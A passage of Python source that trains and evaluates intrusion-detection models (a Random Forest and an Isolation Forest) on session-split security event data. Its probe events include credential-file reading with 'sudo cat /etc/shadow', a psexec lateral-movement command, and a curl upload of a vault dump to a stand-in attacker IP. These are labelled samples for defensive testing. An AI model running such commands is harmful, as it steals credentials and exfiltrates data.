"""
CyberGuard AI — Phase 4.1 Leakage-Free V2 Random Forest + Isolation Forest Pipeline.

Trains and evaluates two independent V2 candidate models under
`backend/app/ml/models/v2.0.0/`:
1. Supervised Random Forest (`rf_pipeline.joblib`) on all 5 classes.
2. Unsupervised Isolation Forest (`iso_pipeline.joblib`) fitted strictly on
   Normal training samples only, with contamination and anomaly threshold selected
   exclusively on Validation data (never on held-out test data), frozen, and
   evaluated once on both the held-out test split and an untouched post-freeze cohort.

Does NOT overwrite V1 `.joblib` artifacts, create `active.json`, or touch `predict.py`.
"""

import hashlib
import json
import os
from datetime import datetime, timezone
from typing import Any, Dict, List, Tuple

import joblib
import numpy as np
import pandas as pd
from sklearn.ensemble import IsolationForest, RandomForestClassifier
from sklearn.impute import SimpleImputer
from sklearn.inspection import permutation_importance
from sklearn.metrics import (
    accuracy_score,
    average_precision_score,
    classification_report,
    confusion_matrix,
    f1_score,
    precision_score,
    recall_score,
    roc_auc_score,
)
from sklearn.model_selection import StratifiedGroupKFold
from sklearn.pipeline import Pipeline
from sklearn.preprocessing import StandardScaler

from backend.app.ml.feature_engineering import (
    DEFAULT_HIGH_RISK_PORTS,
    DEFAULT_TIME_WINDOW_MINUTES,
    FEATURE_COLUMNS_V2,
    FEATURE_SCHEMA_VERSION,
    FEATURE_SPEC_V2,
    extract_features,
)
from backend.app.ml.generate_dataset import (
    CLASSES,
    DEFAULT_SEED,
    V2_FEATURES_CSV,
    build_v2_feature_dataset,
    generate_raw_event_sessions,
    save_v2_dataset,
)
from backend.app.ml.v2_evaluator import (
    V2CandidateEvaluator,
    interpret_combined_detection,
    raw_decision_to_anomaly_score,
)

MODELS_ROOT = os.path.join(os.path.dirname(__file__), "models")
V2_ARTIFACT_DIR = os.path.join(MODELS_ROOT, "v2.0.0")


def _sha256_file(path: str) -> str:
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(65536), b""):
            h.update(chunk)
    return h.hexdigest()


def split_sessions_60_20_20(
    df: pd.DataFrame,
    seed: int = DEFAULT_SEED,
) -> Tuple[pd.DataFrame, pd.DataFrame, pd.DataFrame]:
    """
    Leakage-free 60/20/20 split grouped strictly by `session_id` via StratifiedGroupKFold.
    """
    X_idx = np.arange(len(df))
    y_all = np.asarray(df["attack_type"].values, dtype=str)
    groups_all = np.asarray(df["session_id"].values, dtype=str)

    outer_cv = StratifiedGroupKFold(n_splits=5, shuffle=True, random_state=seed)
    trainval_idx, test_idx = next(outer_cv.split(X_idx, y_all, groups_all))

    df_trainval = df.iloc[trainval_idx].reset_index(drop=True)
    df_test = df.iloc[test_idx].reset_index(drop=True)

    y_tv = np.asarray(df_trainval["attack_type"].values, dtype=str)
    groups_tv = np.asarray(df_trainval["session_id"].values, dtype=str)
    inner_cv = StratifiedGroupKFold(n_splits=4, shuffle=True, random_state=seed)
    train_rel_idx, val_rel_idx = next(inner_cv.split(np.arange(len(df_trainval)), y_tv, groups_tv))

    df_train = df_trainval.iloc[train_rel_idx].reset_index(drop=True)
    df_val = df_trainval.iloc[val_rel_idx].reset_index(drop=True)

    s_train = set(df_train["session_id"])
    s_val = set(df_val["session_id"])
    s_test = set(df_test["session_id"])
    assert s_train.isdisjoint(s_val), "Leakage detected between train and val sessions!"
    assert s_train.isdisjoint(s_test), "Leakage detected between train and test sessions!"
    assert s_val.isdisjoint(s_test), "Leakage detected between val and test sessions!"

    return df_train, df_val, df_test


def _build_rf_pipeline(params: Dict[str, Any], seed: int = DEFAULT_SEED) -> Pipeline:
    clf = RandomForestClassifier(
        n_estimators=params["n_estimators"],
        max_depth=params["max_depth"],
        min_samples_split=params["min_samples_split"],
        min_samples_leaf=params["min_samples_leaf"],
        max_features=params["max_features"],
        class_weight=params["class_weight"],
        random_state=seed,
        n_jobs=-1,
    )
    return Pipeline([("imputer", SimpleImputer(strategy="median")), ("classifier", clf)])


def _build_iso_pipeline(contamination: float, seed: int = DEFAULT_SEED) -> Pipeline:
    """
    Isolation Forest pipeline fitted strictly on Normal training samples.
    """
    detector = IsolationForest(
        n_estimators=200,
        contamination=contamination,
        max_samples="auto",
        random_state=seed,
        n_jobs=-1,
    )
    return Pipeline([
        ("imputer", SimpleImputer(strategy="median")),
        ("scaler", StandardScaler()),
        ("detector", detector),
    ])


def tune_rf_on_train(
    X_train: np.ndarray,
    y_train: np.ndarray,
    groups_train: np.ndarray,
    seed: int = DEFAULT_SEED,
) -> Tuple[Dict[str, Any], List[Dict[str, Any]]]:
    candidate_configs: List[Dict[str, Any]] = [
        {"name": "baseline_balanced_200", "n_estimators": 200, "max_depth": None, "min_samples_split": 2, "min_samples_leaf": 1, "max_features": "sqrt", "class_weight": "balanced"},
        {"name": "baseline_sub_200", "n_estimators": 200, "max_depth": None, "min_samples_split": 2, "min_samples_leaf": 1, "max_features": "sqrt", "class_weight": "balanced_subsample"},
        {"name": "depth12_leaf2_balanced", "n_estimators": 200, "max_depth": 12, "min_samples_split": 5, "min_samples_leaf": 2, "max_features": "sqrt", "class_weight": "balanced"},
        {"name": "depth14_leaf2_sub", "n_estimators": 250, "max_depth": 14, "min_samples_split": 4, "min_samples_leaf": 2, "max_features": "sqrt", "class_weight": "balanced_subsample"},
        {"name": "depth16_leaf3_balanced", "n_estimators": 250, "max_depth": 16, "min_samples_split": 6, "min_samples_leaf": 3, "max_features": "sqrt", "class_weight": "balanced"},
        {"name": "depth16_feat05_balanced", "n_estimators": 250, "max_depth": 16, "min_samples_split": 5, "min_samples_leaf": 2, "max_features": 0.5, "class_weight": "balanced"},
        {"name": "depth20_leaf2_balanced", "n_estimators": 300, "max_depth": 20, "min_samples_split": 4, "min_samples_leaf": 2, "max_features": 0.5, "class_weight": "balanced"},
        {"name": "depth14_unweighted", "n_estimators": 250, "max_depth": 14, "min_samples_split": 5, "min_samples_leaf": 2, "max_features": "sqrt", "class_weight": None},
    ]

    cv = StratifiedGroupKFold(n_splits=5, shuffle=True, random_state=seed)
    cv_results: List[Dict[str, Any]] = []

    for cfg in candidate_configs:
        fold_macro_f1: List[float] = []
        fold_lat_recall: List[float] = []
        fold_acc: List[float] = []
        for tr_idx, va_idx in cv.split(X_train, y_train, groups_train):
            pipe = _build_rf_pipeline(cfg, seed=seed)
            pipe.fit(X_train[tr_idx], y_train[tr_idx])
            preds = pipe.predict(X_train[va_idx])
            fold_macro_f1.append(float(f1_score(y_train[va_idx], preds, average="macro", zero_division=0)))
            lat_rec = float(recall_score(y_train[va_idx], preds, labels=["Lateral Movement"], average="macro", zero_division=0))
            fold_lat_recall.append(lat_rec)
            fold_acc.append(float(accuracy_score(y_train[va_idx], preds)))

        cv_results.append({
            **cfg,
            "cv_macro_f1_mean": round(float(np.mean(fold_macro_f1)), 5),
            "cv_macro_f1_std": round(float(np.std(fold_macro_f1)), 5),
            "cv_lateral_recall_mean": round(float(np.mean(fold_lat_recall)), 5),
            "cv_accuracy_mean": round(float(np.mean(fold_acc)), 5),
        })

    cv_results.sort(key=lambda r: r["cv_macro_f1_mean"], reverse=True)
    return cv_results[0], cv_results


def compute_detailed_evaluation(
    y_true: np.ndarray,
    y_pred: np.ndarray,
    class_order: List[str] = CLASSES,
) -> Dict[str, Any]:
    acc = float(accuracy_score(y_true, y_pred))
    macro_p = float(precision_score(y_true, y_pred, labels=class_order, average="macro", zero_division=0))
    macro_r = float(recall_score(y_true, y_pred, labels=class_order, average="macro", zero_division=0))
    macro_f1 = float(f1_score(y_true, y_pred, labels=class_order, average="macro", zero_division=0))
    weighted_f1 = float(f1_score(y_true, y_pred, labels=class_order, average="weighted", zero_division=0))

    report_dict = classification_report(
        y_true, y_pred, labels=class_order, output_dict=True, zero_division=0
    )
    cm = confusion_matrix(y_true, y_pred, labels=class_order)

    normal_idx = class_order.index("Normal")
    normal_row = cm[normal_idx]
    total_normal = int(normal_row.sum())
    normal_fp_total = int(total_normal - normal_row[normal_idx])
    normal_fpr = float(normal_fp_total / total_normal) if total_normal > 0 else 0.0
    normal_fp_breakdown = {
        class_order[j]: int(normal_row[j])
        for j in range(len(class_order))
        if j != normal_idx
    }

    per_class: Dict[str, Any] = {}
    attack_fnr: Dict[str, Any] = {}
    for i, cls in enumerate(class_order):
        cls_metrics = report_dict[cls]
        support = int(cls_metrics["support"])
        recall_val = float(cls_metrics["recall"])
        per_class[cls] = {
            "precision": round(float(cls_metrics["precision"]), 5),
            "recall": round(recall_val, 5),
            "f1": round(float(cls_metrics["f1-score"]), 5),
            "support": support,
        }
        if cls != "Normal":
            missed_total = int(support - cm[i, i])
            predicted_as_normal = int(cm[i, normal_idx])
            attack_fnr[cls] = {
                "miss_rate_1_minus_recall": round(1.0 - recall_val, 5),
                "missed_total_count": missed_total,
                "benign_bypass_fnr": round(float(predicted_as_normal / support), 5) if support > 0 else 0.0,
                "predicted_as_normal_count": predicted_as_normal,
                "support": support,
            }

    return {
        "accuracy": round(acc, 5),
        "macro_precision": round(macro_p, 5),
        "macro_recall": round(macro_r, 5),
        "macro_f1": round(macro_f1, 5),
        "weighted_f1": round(weighted_f1, 5),
        "per_class": per_class,
        "confusion_matrix": {
            "labels": class_order,
            "matrix": cm.tolist(),
        },
        "normal_false_positive_rate": round(normal_fpr, 5),
        "normal_false_positive_count": normal_fp_total,
        "normal_total": total_normal,
        "normal_fp_breakdown": normal_fp_breakdown,
        "attack_false_negative_rates": attack_fnr,
        "text_classification_report": classification_report(
            y_true, y_pred, labels=class_order, digits=4, zero_division=0
        ),
    }


def _score_distribution(scores: np.ndarray) -> Dict[str, Any]:
    if len(scores) == 0:
        return {"count": 0}
    return {
        "count": int(len(scores)),
        "min": round(float(np.min(scores)), 5),
        "p10": round(float(np.percentile(scores, 10)), 5),
        "median": round(float(np.median(scores)), 5),
        "mean": round(float(np.mean(scores)), 5),
        "p90": round(float(np.percentile(scores, 90)), 5),
        "max": round(float(np.max(scores)), 5),
    }


def _eval_threshold_metrics(
    y_true_labels: np.ndarray,
    anomaly_scores: np.ndarray,
    threshold: float,
) -> Dict[str, Any]:
    y_bin = (y_true_labels != "Normal").astype(int)
    y_pred_bin = (anomaly_scores >= threshold).astype(int)

    normal_mask = y_bin == 0
    attack_mask = y_bin == 1
    normal_fpr = float(np.mean(y_pred_bin[normal_mask] == 1)) if np.any(normal_mask) else 0.0
    attack_recall = float(np.mean(y_pred_bin[attack_mask] == 1)) if np.any(attack_mask) else 0.0

    per_class_detection: Dict[str, float] = {}
    for cls in CLASSES:
        if cls == "Normal":
            continue
        cls_mask = y_true_labels == cls
        per_class_detection[cls] = round(float(np.mean(y_pred_bin[cls_mask] == 1)), 5) if np.any(cls_mask) else 0.0

    return {
        "threshold": round(float(threshold), 3),
        "precision": round(float(precision_score(y_bin, y_pred_bin, zero_division=0)), 5),
        "recall": round(attack_recall, 5),
        "f1": round(float(f1_score(y_bin, y_pred_bin, zero_division=0)), 5),
        "normal_false_positive_rate": round(normal_fpr, 5),
        "per_attack_detection_rate": per_class_detection,
    }


MAX_VALIDATION_NORMAL_FPR = 0.08


def select_isolation_forest_on_validation(
    X_train_normal: np.ndarray,
    n_attack_excluded: int,
    X_val: np.ndarray,
    y_val: np.ndarray,
    val_is_cold: np.ndarray,
    seed: int = DEFAULT_SEED,
    max_normal_fpr: float = MAX_VALIDATION_NORMAL_FPR,
) -> Tuple[Pipeline, float, float, Dict[str, Any], Dict[str, Any]]:
    """
    Fits Isolation Forest candidates strictly on Normal training samples only and selects
    BOTH `contamination` and the operational `threshold` strictly on Validation data.

    Held-out test data is intentionally NOT accepted by this function so test metrics can
    never influence model or threshold selection.
    """
    n_normal_train = int(len(X_train_normal))
    contaminations = [0.01, 0.03, 0.05, 0.08, 0.10]
    thresholds = [0.45, 0.48, 0.50, 0.52, 0.55, 0.60, 0.65]

    y_val_bin = (y_val != "Normal").astype(int)
    cold_mask = np.asarray(val_is_cold, dtype=bool)
    seq_mask = ~cold_mask

    contamination_comparison: List[Dict[str, Any]] = []
    best_iso_pipe: Pipeline = None  # type: ignore[assignment]
    best_contam = 0.08
    best_contam_rank = -1.0

    for c in contaminations:
        pipe = _build_iso_pipeline(contamination=c, seed=seed)
        # Fit strictly on Normal training rows only
        pipe.fit(X_train_normal)

        val_raw = pipe.decision_function(X_val)
        val_scores = np.asarray(raw_decision_to_anomaly_score(val_raw), dtype=np.float64)
        roc_auc = float(roc_auc_score(y_val_bin, val_scores))
        pr_auc = float(average_precision_score(y_val_bin, val_scores))
        default_metrics = _eval_threshold_metrics(y_val, val_scores, threshold=0.50)

        entry = {
            "contamination": c,
            "val_roc_auc": round(roc_auc, 5),
            "val_pr_auc": round(pr_auc, 5),
            "at_default_threshold_0_50": default_metrics,
        }
        contamination_comparison.append(entry)

        # Validation-only contamination selection at the natural 0.50 boundary:
        # prefer candidates within the SOC Normal FPR budget, breaking ties by validation F1.
        within_budget = default_metrics["normal_false_positive_rate"] <= max_normal_fpr
        rank_score = (10.0 if within_budget else 0.0) + float(default_metrics["f1"])
        if rank_score > best_contam_rank:
            best_contam_rank = rank_score
            best_iso_pipe = pipe
            best_contam = c

    # Validation-only threshold sweep for the selected contamination
    val_raw_best = best_iso_pipe.decision_function(X_val)
    val_scores_best = np.asarray(raw_decision_to_anomaly_score(val_raw_best), dtype=np.float64)
    val_roc_auc = float(roc_auc_score(y_val_bin, val_scores_best))
    val_pr_auc = float(average_precision_score(y_val_bin, val_scores_best))

    val_threshold_sweep: List[Dict[str, Any]] = []
    for t in thresholds:
        overall_m = _eval_threshold_metrics(y_val, val_scores_best, t)
        cold_m = _eval_threshold_metrics(y_val[cold_mask], val_scores_best[cold_mask], t) if np.any(cold_mask) else {}
        seq_m = _eval_threshold_metrics(y_val[seq_mask], val_scores_best[seq_mask], t) if np.any(seq_mask) else {}
        meets_budget = bool(overall_m["normal_false_positive_rate"] <= max_normal_fpr)
        # Balanced validation utility (overall + sequential + cold-start F1), NOT blind max raw F1
        utility = (
            0.50 * float(overall_m["f1"])
            + 0.30 * float(seq_m.get("f1", overall_m["f1"]))
            + 0.20 * float(cold_m.get("f1", overall_m["f1"]))
        )
        val_threshold_sweep.append({
            **overall_m,
            "meets_normal_fpr_budget": meets_budget,
            "validation_selection_utility": round(utility, 5),
            "cold_start_validation": {
                "num_events": int(np.sum(cold_mask)),
                "precision": cold_m.get("precision"),
                "recall": cold_m.get("recall"),
                "f1": cold_m.get("f1"),
                "normal_false_positive_rate": cold_m.get("normal_false_positive_rate"),
            },
            "sequential_validation": {
                "num_events": int(np.sum(seq_mask)),
                "precision": seq_m.get("precision"),
                "recall": seq_m.get("recall"),
                "f1": seq_m.get("f1"),
                "normal_false_positive_rate": seq_m.get("normal_false_positive_rate"),
            },
        })

    eligible = [m for m in val_threshold_sweep if m["meets_normal_fpr_budget"]]
    best_thr_metrics = max(
        eligible if eligible else [min(val_threshold_sweep, key=lambda m: m["normal_false_positive_rate"])],
        key=lambda m: m["validation_selection_utility"],
    )
    selected_threshold = float(best_thr_metrics["threshold"])

    # Training metrics (Normal-only training fold at frozen threshold)
    train_raw = best_iso_pipe.decision_function(X_train_normal)
    train_scores = np.asarray(raw_decision_to_anomaly_score(train_raw), dtype=np.float64)
    train_flagged_normal = int(np.sum(train_scores >= selected_threshold))

    validation_metrics = {
        "split": "validation (seed=42, 20% sessions)",
        "roc_auc": round(val_roc_auc, 5),
        "pr_auc": round(val_pr_auc, 5),
        "selected_threshold_metrics": best_thr_metrics,
        "score_distributions": {
            "normal_validation": _score_distribution(val_scores_best[y_val == "Normal"]),
            "all_attacks_validation": _score_distribution(val_scores_best[y_val != "Normal"]),
            "per_class_validation": {
                cls: _score_distribution(val_scores_best[y_val == cls]) for cls in CLASSES
            },
        },
    }

    training_metrics = {
        "split": "training_normal_only (seed=42, Normal subset of 60% sessions)",
        "normal_training_samples_used": n_normal_train,
        "attack_training_samples_excluded": int(n_attack_excluded),
        "validation_or_test_used_in_fit": False,
        "normal_false_positive_rate_at_frozen_threshold": round(float(train_flagged_normal / max(1, n_normal_train)), 5),
        "normal_flagged_count": train_flagged_normal,
        "roc_auc": None,
        "roc_auc_note": "ROC-AUC is undefined on Normal-only training fold (single class).",
        "normal_training_score_distribution": _score_distribution(train_scores),
    }

    threshold_report = {
        "model_version": "v2.0.0",
        "phase": "Phase 4.1 (Validation-Only Threshold Selection Correction)",
        "evaluated_at_utc": datetime.now(timezone.utc).isoformat(),
        "threshold_selection_split": "validation_only",
        "test_set_used_in_threshold_selection": False,
        "selected_contamination": best_contam,
        "selected_threshold": selected_threshold,
        "selection_policy": {
            "max_validation_normal_fpr": max_normal_fpr,
            "utility_formula": "0.50 * val_overall_f1 + 0.30 * val_sequential_f1 + 0.20 * val_cold_start_f1",
            "rationale": (
                "Avoids blindly picking the threshold with highest raw F1 when doing so produces "
                "excessive SOC false alarms (e.g., Normal FPR > 8%); balances overall attack recall, "
                "cold-start detection, sequential detection, and Normal false-positive control strictly on Validation."
            ),
        },
        "contamination_comparison_validation": contamination_comparison,
        "validation_threshold_sweep": val_threshold_sweep,
    }

    return best_iso_pipe, best_contam, selected_threshold, {
        "training_metrics": training_metrics,
        "validation_metrics": validation_metrics,
    }, threshold_report


def evaluate_frozen_isolation_forest(
    iso_pipe: Pipeline,
    frozen_threshold: float,
    X_eval: np.ndarray,
    y_eval: np.ndarray,
    eval_is_cold: np.ndarray,
    split_description: str,
    evaluation_status: str,
) -> Dict[str, Any]:
    """
    Evaluates an already-frozen Isolation Forest pipeline and frozen threshold ONCE on a
    target evaluation dataset. Performs NO contamination search or threshold sweep.
    """
    y_bin = (y_eval != "Normal").astype(int)
    cold_mask = np.asarray(eval_is_cold, dtype=bool)
    seq_mask = ~cold_mask

    raw_dec = iso_pipe.decision_function(X_eval)
    scores = np.asarray(raw_decision_to_anomaly_score(raw_dec), dtype=np.float64)

    return {
        "split": split_description,
        "evaluation_status": evaluation_status,
        "frozen_before_evaluation": True,
        "frozen_threshold_evaluated": round(float(frozen_threshold), 3),
        "roc_auc": round(float(roc_auc_score(y_bin, scores)), 5),
        "pr_auc": round(float(average_precision_score(y_bin, scores)), 5),
        "selected_threshold_metrics": _eval_threshold_metrics(y_eval, scores, frozen_threshold),
        "cold_start_metrics": {
            "num_events": int(np.sum(cold_mask)),
            **_eval_threshold_metrics(y_eval[cold_mask], scores[cold_mask], frozen_threshold),
        },
        "sequential_metrics": {
            "num_events": int(np.sum(seq_mask)),
            **_eval_threshold_metrics(y_eval[seq_mask], scores[seq_mask], frozen_threshold),
        },
        "score_distributions": {
            "normal": _score_distribution(scores[y_eval == "Normal"]),
            "all_attacks": _score_distribution(scores[y_eval != "Normal"]),
            "per_class": {
                cls: _score_distribution(scores[y_eval == cls]) for cls in CLASSES
            },
        },
    }


def evaluate_cold_start_and_probes(
    rf_pipe: Pipeline,
    df_test: pd.DataFrame,
    iso_pipe: Pipeline,
    anomaly_threshold: float,
) -> Dict[str, Any]:
    """
    Separately evaluates cold-start events (first event in session, history=[])
    vs sequential events (preceded by chronological history) on the held-out test set,
    plus explicit diagnostic probes.
    """
    is_cold = (df_test.groupby("session_id").cumcount() == 0).values
    df_cold = df_test[is_cold].reset_index(drop=True)
    df_seq = df_test[~is_cold].reset_index(drop=True)

    X_cold = np.asarray(df_cold[FEATURE_COLUMNS_V2].values, dtype=np.float64)
    y_cold = np.asarray(df_cold["attack_type"].values, dtype=str)
    X_seq = np.asarray(df_seq[FEATURE_COLUMNS_V2].values, dtype=np.float64)
    y_seq = np.asarray(df_seq["attack_type"].values, dtype=str)

    cold_rf_eval = compute_detailed_evaluation(y_cold, rf_pipe.predict(X_cold), CLASSES)
    seq_rf_eval = compute_detailed_evaluation(y_seq, rf_pipe.predict(X_seq), CLASSES)

    cold_iso_scores = np.asarray(raw_decision_to_anomaly_score(iso_pipe.decision_function(X_cold)), dtype=np.float64)
    seq_iso_scores = np.asarray(raw_decision_to_anomaly_score(iso_pipe.decision_function(X_seq)), dtype=np.float64)

    # Diagnostic standalone & sequential probes
    probes: List[Tuple[str, Dict[str, Any], List[Dict[str, Any]]]] = [
        ("Cold-Start Normal rsync 1MB (EVT-0003)", {"timestamp": "2026-09-22T07:25:00Z", "source_ip": "10.0.1.55", "destination_ip": "10.0.5.20", "username": "backup_service", "device": "backup-node-01", "event_type": "File Synchronization", "status": "Success", "port": 443, "bytes_transferred": 1048576, "command": "/usr/bin/rsync -avz /var/log /backup/", "process_name": "rsync"}, []),
        ("Cold-Start Normal Cloud S3 Sync 8MB", {"timestamp": "2026-09-22T14:00:00Z", "source_ip": "10.0.4.12", "destination_ip": "52.216.10.5", "username": "backup_service", "device": "backup-node-01", "event_type": "File Synchronization", "status": "Success", "port": 443, "bytes_transferred": 8388608, "command": "aws s3 sync /var/backups s3://corp-backup", "process_name": "aws"}, []),
        ("Cold-Start Brute Force (EVT-4003 explicit=7)", {"timestamp": "2026-09-22T10:02:30Z", "source_ip": "198.51.100.42", "destination_ip": "10.0.4.15", "username": "user01", "device": "endpoint-03", "event_type": "Failed Login", "status": "Failure", "port": 22, "bytes_transferred": 1280, "failed_attempts_count": 7}, []),
        ("Cold-Start PrivEsc sudo shadow (EVT-4005)", {"timestamp": "2026-09-22T10:05:10Z", "source_ip": "10.0.4.15", "destination_ip": "10.0.4.15", "username": "user01", "device": "endpoint-03", "event_type": "Privileged Activity", "status": "Success", "port": 0, "bytes_transferred": 12000, "command": "sudo cat /etc/shadow && whoami /priv", "process_name": "sudo"}, []),
        ("Cold-Start Exfil curl 82MB (EVT-4007)", {"timestamp": "2026-09-22T10:07:50Z", "source_ip": "10.0.4.15", "destination_ip": "198.51.100.42", "username": "user01", "device": "endpoint-03", "event_type": "Large Data Transfer", "status": "Success", "port": 4444, "bytes_transferred": 82450000, "command": "curl -X POST https://198.51.100.42:4444/upload -d @vault_dump.tar.gz", "process_name": "curl"}, []),
        ("Cold-Start Lateral SMB psexec", {"timestamp": "2026-09-22T02:15:00Z", "source_ip": "10.0.1.30", "destination_ip": "10.0.4.20", "username": "user01", "device": "workstation-03", "event_type": "SMB Connection", "status": "Success", "port": 445, "bytes_transferred": 45000, "command": "psexec \\\\10.0.4.20 cmd.exe", "process_name": "psexec.exe"}, []),
    ]

    probe_results: List[Dict[str, Any]] = []
    for name, evt, hist in probes:
        vec = extract_features(evt, history=hist)
        probs = rf_pipe.predict_proba(vec)[0]
        classes = list(rf_pipe.named_steps["classifier"].classes_)
        best_idx = int(np.argmax(probs))
        rf_cls = str(classes[best_idx])
        rf_conf = float(probs[best_idx])
        raw_dec = float(iso_pipe.decision_function(vec)[0])
        anom_score = float(raw_decision_to_anomaly_score(raw_dec))
        is_anom = bool(anom_score >= anomaly_threshold)
        probe_results.append({
            "probe_name": name,
            "rf_predicted_class": rf_cls,
            "rf_confidence": round(rf_conf, 4),
            "iso_anomaly_score": round(anom_score, 4),
            "iso_anomaly_decision": is_anom,
            "combined": interpret_combined_detection(rf_cls, rf_conf, is_anom, anom_score),
        })

    return {
        "model_version": "v2.0.0",
        "cold_start_test_subset": {
            "num_events": int(len(df_cold)),
            "rf_metrics": cold_rf_eval,
            "iso_metrics_at_selected_threshold": _eval_threshold_metrics(y_cold, cold_iso_scores, anomaly_threshold),
        },
        "sequential_history_test_subset": {
            "num_events": int(len(df_seq)),
            "rf_metrics": seq_rf_eval,
            "iso_metrics_at_selected_threshold": _eval_threshold_metrics(y_seq, seq_iso_scores, anomaly_threshold),
        },
        "diagnostic_probes": probe_results,
    }


def _compute_combined_cohort_summary(
    evaluator: V2CandidateEvaluator,
    df_eval: pd.DataFrame,
    split_description: str,
    evaluation_status: str,
) -> Dict[str, Any]:
    X_eval = np.asarray(df_eval[FEATURE_COLUMNS_V2].values, dtype=np.float64)
    y_eval = np.asarray(df_eval["attack_type"].values, dtype=str)

    rf_preds = evaluator.rf_pipeline.predict(X_eval)
    rf_probas = np.max(evaluator.rf_pipeline.predict_proba(X_eval), axis=1)
    iso_raw = evaluator.iso_pipeline.decision_function(X_eval)
    iso_scores = np.asarray(raw_decision_to_anomaly_score(iso_raw), dtype=np.float64)
    iso_flags = iso_scores >= evaluator.anomaly_threshold

    verdict_counts: Dict[str, int] = {}
    for rf_c, rf_p, anom_f, anom_s in zip(rf_preds, rf_probas, iso_flags, iso_scores):
        v = interpret_combined_detection(str(rf_c), float(rf_p), bool(anom_f), float(anom_s))["combined_verdict"]
        verdict_counts[v] = verdict_counts.get(v, 0) + 1

    combined_attack_flag = (rf_preds != "Normal") | iso_flags
    y_bin = y_eval != "Normal"
    combined_attack_recall = float(np.mean(combined_attack_flag[y_bin]))
    combined_normal_fpr = float(np.mean(combined_attack_flag[~y_bin]))

    return {
        "split": split_description,
        "evaluation_status": evaluation_status,
        "frozen_threshold_used": round(float(evaluator.anomaly_threshold), 3),
        "total_events": int(len(df_eval)),
        "total_sessions": int(df_eval["session_id"].nunique()),
        "verdict_distribution": verdict_counts,
        "combined_attack_recall_either_model": round(combined_attack_recall, 5),
        "combined_normal_fpr_either_model": round(combined_normal_fpr, 5),
    }


def evaluate_combined_detection_cases(
    evaluator: V2CandidateEvaluator,
    df_test: pd.DataFrame,
    raw_by_event_id: Dict[str, Dict[str, Any]],
    df_untouched: pd.DataFrame = None,
) -> Dict[str, Any]:
    """
    Evaluates the 7 required combined-detection behavioral scenarios on held-out test
    records and realistic probes using strictly independent RF + IsoForest outputs.
    """
    X_test = np.asarray(df_test[FEATURE_COLUMNS_V2].values, dtype=np.float64)
    y_test = np.asarray(df_test["attack_type"].values, dtype=str)

    rf_preds = evaluator.rf_pipeline.predict(X_test)
    rf_probas = np.max(evaluator.rf_pipeline.predict_proba(X_test), axis=1)
    iso_raw = evaluator.iso_pipeline.decision_function(X_test)
    iso_scores = np.asarray(raw_decision_to_anomaly_score(iso_raw), dtype=np.float64)
    iso_flags = iso_scores >= evaluator.anomaly_threshold

    def _pick_case(mask: np.ndarray, case_name: str) -> Dict[str, Any]:
        idxs = np.where(mask)[0]
        if len(idxs) == 0:
            return {"case": case_name, "found_in_held_out_test": False}
        i = int(idxs[0])
        eid = str(df_test.iloc[i]["event_id"])
        raw = raw_by_event_id.get(eid, {})
        interp = interpret_combined_detection(str(rf_preds[i]), float(rf_probas[i]), bool(iso_flags[i]), float(iso_scores[i]))
        return {
            "case": case_name,
            "found_in_held_out_test": True,
            "event_id": eid,
            "true_label": str(y_test[i]),
            "event_type": raw.get("event_type"),
            "rf_predicted_class": str(rf_preds[i]),
            "rf_confidence": round(float(rf_probas[i]), 4),
            "iso_anomaly_score": round(float(iso_scores[i]), 4),
            "iso_anomaly_decision": bool(iso_flags[i]),
            "combined_interpretation": interp,
        }

    # Sequential CG-1021-style case for Case 7
    e_hist = [
        {"timestamp": "2026-09-22T09:58:00Z", "source_ip": "198.51.100.42", "destination_ip": "10.0.4.15", "username": "user01", "device": "endpoint-03", "event_type": "Failed Login", "status": "Failure", "port": 22, "bytes_transferred": 1150, "failed_attempts_count": 1},
        {"timestamp": "2026-09-22T10:00:15Z", "source_ip": "198.51.100.42", "destination_ip": "10.0.4.15", "username": "user01", "device": "endpoint-03", "event_type": "Failed Login", "status": "Failure", "port": 22, "bytes_transferred": 1200, "failed_attempts_count": 3},
        {"timestamp": "2026-09-22T10:02:30Z", "source_ip": "198.51.100.42", "destination_ip": "10.0.4.15", "username": "user01", "device": "endpoint-03", "event_type": "Failed Login", "status": "Failure", "port": 22, "bytes_transferred": 1280, "failed_attempts_count": 7},
        {"timestamp": "2026-09-22T10:03:45Z", "source_ip": "198.51.100.42", "destination_ip": "10.0.4.15", "username": "user01", "device": "endpoint-03", "event_type": "Successful Login", "status": "Success", "port": 22, "bytes_transferred": 4500},
        {"timestamp": "2026-09-22T10:05:10Z", "source_ip": "10.0.4.15", "destination_ip": "10.0.4.15", "username": "user01", "device": "endpoint-03", "event_type": "Privileged Activity", "status": "Success", "port": 0, "bytes_transferred": 12000, "command": "sudo cat /etc/shadow && whoami /priv", "process_name": "sudo"},
        {"timestamp": "2026-09-22T10:06:20Z", "source_ip": "10.0.4.15", "destination_ip": "10.0.4.20", "username": "user01", "device": "server-02", "event_type": "Sensitive Access", "status": "Success", "port": 5432, "bytes_transferred": 850000, "command": "psql -d production_vault -c 'SELECT * FROM customer_vault_records;'", "process_name": "psql"},
    ]
    e_seq_target = {"timestamp": "2026-09-22T10:07:50Z", "source_ip": "10.0.4.15", "destination_ip": "198.51.100.42", "username": "user01", "device": "endpoint-03", "event_type": "Large Data Transfer", "status": "Success", "port": 4444, "bytes_transferred": 82450000, "command": "curl -X POST https://198.51.100.42:4444/upload -d @vault_dump.tar.gz", "process_name": "curl"}
    e_iso_target = dict(e_seq_target)

    case_6 = {"case": "6. Isolated suspicious event with no history (history=[])", **evaluator.evaluate_event(e_iso_target, history=[])}
    case_7 = {"case": "7. Suspicious event with available chronological history", **evaluator.evaluate_event(e_seq_target, history=e_hist)}

    cases = [
        _pick_case((y_test == "Normal") & (rf_preds == "Normal") & (~iso_flags), "1. Normal event with normal anomaly score"),
        _pick_case((y_test == "Normal") & (iso_flags), "2. Normal event with high anomaly score"),
        _pick_case((y_test != "Normal") & (rf_preds != "Normal") & (iso_flags), "3. Attack prediction with high anomaly score"),
        _pick_case((y_test != "Normal") & (rf_preds != "Normal") & (~iso_flags), "4. Attack prediction with low anomaly score"),
        _pick_case((rf_preds == "Normal") & (iso_flags), "5. Normal prediction with high anomaly score"),
        case_6,
        case_7,
    ]

    result: Dict[str, Any] = {
        "model_version": "v2.0.0",
        "phase": "Phase 4.1 (Validation-Only Threshold Selection Correction)",
        "evaluated_at_utc": datetime.now(timezone.utc).isoformat(),
        "rf_and_iso_strictly_independent": True,
        "held_out_test_summary": _compute_combined_cohort_summary(
            evaluator,
            df_test,
